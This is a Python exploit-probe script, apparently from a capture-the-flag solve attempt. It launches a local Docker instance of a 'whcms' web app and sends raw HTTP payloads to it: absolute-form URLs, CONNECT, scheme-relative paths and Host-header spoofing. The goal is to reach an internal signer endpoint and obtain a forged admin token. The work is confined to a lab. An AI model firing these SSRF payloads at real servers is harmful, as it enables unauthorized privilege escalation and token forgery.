#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import json
import os
import shutil
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "http_absolute_form_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-absolute-form"
PORT = 18130


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path):
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    chmod_tree(OUT)


def start_stack():
    run(["docker", "rm", "-f", NAME])
    sh = """
set -euo pipefail
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-08/http_absolute_form_probe/signer.stdout 2> /work/solve/attempt-codex-08/http_absolute_form_probe/signer.stderr &
gosu whcms /app/bin/whcms-web > /work/solve/attempt-codex-08/http_absolute_form_probe/web.stdout 2> /work/solve/attempt-codex-08/http_absolute_form_probe/web.stderr &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{PORT}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(120):
        try:
            with socket.create_connection(("127.0.0.1", PORT), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("web stack not ready")


def raw_request(label: str, request: bytes):
    with socket.create_connection(("127.0.0.1", PORT), timeout=3) as s:
        s.settimeout(1)
        s.sendall(request)
        chunks = []
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
            if sum(len(c) for c in chunks) > 65536:
                break
    raw = b"".join(chunks)
    return {
        "label": label,
        "request_prefix": request[:300].decode("utf-8", "replace"),
        "response_prefix": raw[:1200].decode("utf-8", "replace"),
        "response_len": len(raw),
    }


def main():
    copy_runtime()
    proc = None
    body = b'{"username":"whale","role":"admin"}'
    secret = (RUNTIME / "run" / "signer_secret").read_text().strip().encode()
    cases = [
        ("absolute_get_sign_token", b"GET http://127.0.0.1:9100/sign-token HTTP/1.1\r\nHost: victim\r\nConnection: close\r\n\r\n"),
        (
            "absolute_post_sign_token_no_secret",
            b"POST http://127.0.0.1:9100/sign-token HTTP/1.1\r\nHost: victim\r\nContent-Type: application/json\r\nContent-Length: "
            + str(len(body)).encode()
            + b"\r\nConnection: close\r\n\r\n"
            + body,
        ),
        (
            "absolute_post_sign_token_with_secret_control",
            b"POST http://127.0.0.1:9100/sign-token HTTP/1.1\r\nHost: victim\r\nContent-Type: application/json\r\nx-whcms-internal: "
            + secret
            + b"\r\nContent-Length: "
            + str(len(body)).encode()
            + b"\r\nConnection: close\r\n\r\n"
            + body,
        ),
        ("connect_signer", b"CONNECT 127.0.0.1:9100 HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nConnection: close\r\n\r\n"),
        ("scheme_relative_signer", b"GET //127.0.0.1:9100/sign-token HTTP/1.1\r\nHost: victim\r\nConnection: close\r\n\r\n"),
        (
            "host_signer_path_sign_token",
            b"POST /sign-token HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nContent-Type: application/json\r\nContent-Length: "
            + str(len(body)).encode()
            + b"\r\nConnection: close\r\n\r\n"
            + body,
        ),
    ]
    try:
        proc = start_stack()
        results = [raw_request(label, req) for label, req in cases]
        summary = {
            "case_count": len(results),
            "signer_like_responses": [
                r["label"]
                for r in results
                if "FAKE" in r["response_prefix"] or '"token"' in r["response_prefix"] or "invalid secret" in r["response_prefix"].lower()
            ],
            "statuses": {r["label"]: r["response_prefix"].splitlines()[0] if r["response_prefix"] else "" for r in results},
        }
        (OUT / "report.json").write_text(json.dumps({"summary": summary, "results": results}, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()


if __name__ == "__main__":
    main()
